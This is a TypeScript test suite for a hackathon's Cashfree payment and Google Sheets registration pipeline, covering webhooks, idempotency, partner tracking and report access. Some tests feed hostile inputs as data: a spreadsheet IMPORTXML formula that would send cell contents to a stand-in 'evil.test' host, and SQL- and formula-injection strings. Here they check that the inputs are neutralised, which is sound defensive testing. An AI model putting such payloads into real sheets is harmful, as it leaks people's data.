// The way a paid registration travels: api/cashfree.js -> the Google Sheet script -> the sheet.
// Both real files run here; only Cashfree and the spreadsheet itself are stand-ins.
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { randomUUID } from "node:crypto";
import vm from "node:vm";
import cashfree from "../api/cashfree.js";

type Row = Record<string, string>;
let tabs: Record<string, string[][]>;
let orders: Record<string, Record<string, any>>;
let sheetUp: boolean;
let doPost: (e: unknown) => string;

/** A leading apostrophe tells Sheets "this is plain text"; it is not part of the value. "=…" without one is run as a formula. */
const typed = (v: unknown) => (String(v).startsWith("'") ? String(v).slice(1) : /^[=+@-]/.test(String(v)) ? `FORMULA(${v})` : String(v));
function sheet(name: string) {
  const rows = (tabs[name] ??= []);
  return {
    getLastRow: () => rows.length,
    getLastColumn: () => Math.max(0, ...rows.map((r) => r.length)),
    appendRow: (r: unknown[]) => void rows.push(r.map(typed)),
    getRange: (r: number, c: number, h = 1, w = 1) => ({
      getValues: () => Array.from({ length: h }, (_, y) => Array.from({ length: w }, (_, x) => rows[r - 1 + y]?.[c - 1 + x] ?? "")),
      setValue: (v: unknown) => void ((rows[r - 1] ??= [])[c - 1] = typed(v)),
      setValues: (v: unknown[][]) => v.forEach((line, y) => line.forEach((x, i) => void ((rows[r - 1 + y] ??= [])[c - 1 + i] = typed(x)))),
    }),
  };
}
const list = (name: string): Row[] => (tabs[name] ?? []).slice(1).map((r) => Object.fromEntries(tabs[name][0].map((h, i) => [h, r[i] ?? ""])));

const SHEET = "https://sheet.test/exec";
beforeEach(() => {
  tabs = {};
  orders = {};
  sheetUp = true;
  delete process.env.VERCEL_ENV;
  Object.assign(process.env, { CASHFREE_CLIENT_ID: "x", CASHFREE_CLIENT_SECRET: "x", VITE_GOOGLE_SHEETS_ENDPOINT: SHEET });
  const box: Record<string, any> = {
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: (n: string) => (tabs[n] ? sheet(n) : null), insertSheet: sheet }) },
    Utilities: { getUuid: randomUUID },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k: string) => (k === "REPORT_KEY" ? "sheet-key" : null) }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    ContentService: { MimeType: { JSON: 1 }, createTextOutput: (t: string) => ({ setMimeType: () => t }) },
  };
  vm.createContext(box);
  vm.runInContext(readFileSync(new URL("../scripts/google-sheets-apps-script.gs", import.meta.url), "utf8"), box);
  doPost = box.doPost;
  globalThis.fetch = (async (url: string, init: RequestInit = {}) => {
    const answer = (status: number, body: unknown) => new Response(JSON.stringify(body), { status });
    if (url === SHEET) return sheetUp ? new Response(doPost({ postData: { contents: init.body } })) : answer(500, {});
    assert.match(url, /^https:\/\/api\.cashfree\.com\/pg\/orders/);
    if (init.method === "POST") {
      const order = JSON.parse(String(init.body));
      orders[order.order_id] = { ...order, order_status: "ACTIVE" };
      return answer(200, { payment_session_id: "session" });
    }
    const order = orders[decodeURIComponent(url.split("/").pop()!)];
    return order ? answer(200, order) : answer(404, { message: "Order Reference Id does not exist" });
  }) as typeof fetch;
  console.error = () => {};
});

async function call(method: string, url: string, body?: unknown) {
  let text = "";
  const res = { statusCode: 0, setHeader() {}, end: (t: string) => void (text = t) };
  await cashfree({ method, url, body, headers: { host: "www.yugmahack.xyz", "x-forwarded-proto": "https" } }, res);
  return { status: res.statusCode, body: JSON.parse(text) };
}
const PERSON = {
  fullName: "Asha Test", role: "Developer", phone: "+91 99999 99999", whatsapp: "+91 99999 99999", email: "asha@example.com", city: "Indore",
  experience: "First hackathon", heard: "Other", teamStatus: "I have a team", teamName: "Testers", travel: "I can travel to Indore", idea: "", aid: "", portfolio: "", linkedin: "", terms: true,
  teamMembers: [{ name: "Ravi Test", github: "https://github.com/x", linkedin: "https://linkedin.com/in/x" }],
};
const start = async (values: object = PERSON) => (await call("POST", "/api/cashfree", values)).body;
const notify = (orderId: string) => call("POST", "/api/cashfree?notify=1", { type: "PAYMENT_SUCCESS_WEBHOOK", data: { order: { order_id: orderId } } });
/** What the page sends when someone comes back from paying. */
const back = (order: Record<string, any>, values: object = PERSON) =>
  JSON.parse(doPost({ postData: { contents: JSON.stringify({ form: "Participant", data: { ...values, cashfreeOrderId: order.orderId, paymentStatus: "PAID", paymentAmount: order.totalAmount, pricePerMember: 119, paidMemberCount: order.memberCount } }) } }));

test("a registration is in the sheet, unpaid, before the payment page opens", async () => {
  const order = await start();
  const [p, ...rest] = list("Participant");
  assert.equal(rest.length, 0);
  assert.equal(p.cashfreeOrderId, order.orderId);
  assert.equal(p.paymentStatus, "NOT PAID YET");
  assert.equal(p.fullName, "Asha Test");
  assert.equal(p.paymentAmount, "238");
  assert.deepEqual(list("Teams").map((m) => m.memberName), ["Asha Test", "Ravi Test"]);
});

test("someone who pays and never comes back is marked paid", async () => {
  const order = await start();
  orders[order.orderId].order_status = "PAID";
  assert.deepEqual((await notify(order.orderId)).body, { paid: true });
  assert.deepEqual(list("Participant").map((p) => [p.fullName, p.paymentStatus]), [["Asha Test", "PAID"]]);
  assert.equal(list("Teams").length, 2);
});

test("notice and return, in either order and repeated, leave one paid row and one team", async () => {
  for (const steps of [["notify", "back"], ["back", "notify"], ["notify", "notify", "back", "back"]]) {
    tabs = {};
    const order = await start();
    const { participantId, teamId } = list("Participant")[0];
    orders[order.orderId].order_status = "PAID";
    for (const s of steps) s === "notify" ? await notify(order.orderId) : assert.equal(back(order).ok, true);
    const rows = list("Participant");
    assert.equal(rows.length, 1, steps.join());
    assert.deepEqual([rows[0].paymentStatus, rows[0].participantId, rows[0].teamId], ["PAID", participantId, teamId]);
    assert.equal(list("Teams").length, 2, steps.join());
  }
});

test("a notice is only believed if Cashfree itself says the order is paid", async () => {
  const order = await start();
  assert.equal((await notify(order.orderId)).body.paid, false);
  assert.equal(list("Participant")[0].paymentStatus, "NOT PAID YET");
  assert.equal((await notify("yugma_1_madeup")).status, 200);
  assert.equal((await call("POST", "/api/cashfree?notify=1", { type: "WEBHOOK", data: { test: true } })).status, 200);
  assert.equal(list("Participant").length, 1);
});

test("the sheet being down never blocks a payment, and nobody who paid is lost", async () => {
  sheetUp = false;
  const order = await start();
  assert.equal(order.paymentSessionId, "session");
  orders[order.orderId].order_status = "PAID";
  assert.equal((await notify(order.orderId)).status, 500, "Cashfree must try again later");
  sheetUp = true;
  assert.equal((await notify(order.orderId)).status, 200);
  assert.deepEqual(list("Participant").map((p) => [p.fullName, p.email, p.phone, p.paymentStatus]), [["Asha Test", "asha@example.com", "9999999999", "PAID"]]);
  back(order);
  assert.deepEqual(list("Participant").map((p) => [p.city, p.teamName, p.paymentStatus]), [["Indore", "Testers", "PAID"]]);
  assert.equal(list("Teams").length, 2);
});

test("a late first save never turns paid back into unpaid", async () => {
  const order = await start();
  back(order);
  doPost({ postData: { contents: JSON.stringify({ form: "Participant", data: { ...PERSON, cashfreeOrderId: order.orderId, paymentStatus: "NOT PAID YET", paymentAmount: 238 } }) } });
  assert.deepEqual(list("Participant").map((p) => p.paymentStatus), ["PAID"]);
});

test("an older sheet and the published page keep working with the new script", () => {
  tabs.Participant = [["fullName", "email", "cashfreeOrderId", "paymentStatus", "participantId"], ["Before", "b@example.com", "yugma_0_old", "PAID", "YGM-P-OLD"]];
  back({ orderId: "yugma_2_new", totalAmount: 238, memberCount: 2 });
  assert.deepEqual(list("Participant").map((p) => [p.fullName, p.paymentStatus, p.participantId === "YGM-P-OLD"]), [["Before", "PAID", true], ["Asha Test", "PAID", false]]);
});

test("nothing a visitor types can run as a formula in the sheet", async () => {
  await start({ ...PERSON, idea: '=IMPORTXML("https://evil.test?"&A1,"//a")', city: "@SUM(1)" });
  const p = list("Participant")[0];
  assert.equal(p.idea, '=IMPORTXML("https://evil.test?"&A1,"//a")');
  assert.equal(p.phone, "+91 99999 99999");
  assert.ok(!JSON.stringify(tabs).includes("FORMULA("));
});

test("Cashfree is told where to report the payment, over https only", async () => {
  const order = await start();
  assert.equal(orders[order.orderId].order_meta.notify_url, "https://www.yugmahack.xyz/api/cashfree?notify=1");
});

test("a partner's link is written on the registration and on the payment order", async () => {
  const order = await start({ ...PERSON, partnerRef: "pydata-indore" });
  assert.equal(list("Participant")[0].partner_ref, "pydata-indore");
  assert.equal(orders[order.orderId].order_tags.partner_ref, "pydata-indore");
  orders[order.orderId].order_status = "PAID";
  await notify(order.orderId);
  back(order);
  assert.deepEqual(list("Participant").map((p) => [p.paymentStatus, p.partner_ref]), [["PAID", "pydata-indore"]]);
  assert.equal((await call("GET", `/api/cashfree?order_id=${order.orderId}`)).body.partnerRef, "pydata-indore");
});

test("a wrong partner is dropped and the registration goes through as usual", async () => {
  for (const partnerRef of [undefined, "", "nobody", "pydata-indore' OR 1=1", "=HYPERLINK(1)", 7, null, { slug: "pydata-indore" }, ["pydata-indore"], "x".repeat(5000)]) {
    tabs = {};
    const order = await start({ ...PERSON, partnerRef });
    assert.equal(order.paymentSessionId, "session", String(partnerRef));
    assert.equal(list("Participant")[0].partner_ref, "");
    assert.ok(!("partner_ref" in orders[order.orderId].order_tags));
  }
});

test("the partner is not lost when the sheet was down while they registered", async () => {
  sheetUp = false;
  const order = await start({ ...PERSON, partnerRef: "PyData Indore" });
  sheetUp = true;
  orders[order.orderId].order_status = "PAID";
  await notify(order.orderId);
  assert.equal(list("Participant")[0].partner_ref, "pydata-indore");
});

test("an existing sheet gets the new column by itself and keeps its rows", async () => {
  tabs.Participant = [["receivedAt", "fullName", "cashfreeOrderId", "paymentStatus"], ["2026-12-20", "Before", "yugma_0_old", "PAID"]];
  await start({ ...PERSON, partnerRef: "pydata-indore" });
  assert.deepEqual(list("Participant").map((p) => [p.fullName, p.paymentStatus, p.partner_ref]), [["Before", "PAID", ""], ["Asha Test", "NOT PAID YET", "pydata-indore"]]);
});

test("a registration on a preview deployment is marked as a test, one on the live site is not", async () => {
  process.env.VERCEL_ENV = "production";
  const live = await start();
  process.env.VERCEL_ENV = "preview";
  const preview = await start();
  assert.deepEqual([orders[live.orderId], orders[preview.orderId]].map((o) => o.order_tags.is_test), [undefined, "yes"]);
  assert.deepEqual(list("Participant").map((p) => p.isTest), ["false", "true"]);
});

test("the sheet gives its rows to the report only for the right key", async () => {
  await start({ ...PERSON, partnerRef: "pydata-indore" });
  const read = (key?: string) => JSON.parse(doPost({ postData: { contents: JSON.stringify({ form: "PartnerReport", key }) } }));
  for (const key of [undefined, "", "null", "wrong"]) assert.deepEqual(read(key), { ok: false, message: "Not allowed." });
  const { rows } = read("sheet-key");
  assert.equal(rows.length, 1);
  assert.equal(rows[0].partner_ref, "pydata-indore");
  assert.ok(!("city" in rows[0]) && !("idea" in rows[0]), "only what the report needs");
});

test("coming back marks the row paid from the server, and a sheet that is down doesn't hide the result", async () => {
  const order = await start({ ...PERSON, partnerRef: "pydata-indore" });
  orders[order.orderId].order_status = "PAID";
  sheetUp = false;
  assert.equal((await call("GET", `/api/cashfree?order_id=${order.orderId}`)).body.orderStatus, "PAID");
  sheetUp = true;
  await call("GET", `/api/cashfree?order_id=${order.orderId}`);
  assert.deepEqual(list("Participant").map((p) => [p.fullName, p.city, p.paymentStatus, p.partner_ref]), [["Asha Test", "Indore", "PAID", "pydata-indore"]]);
});
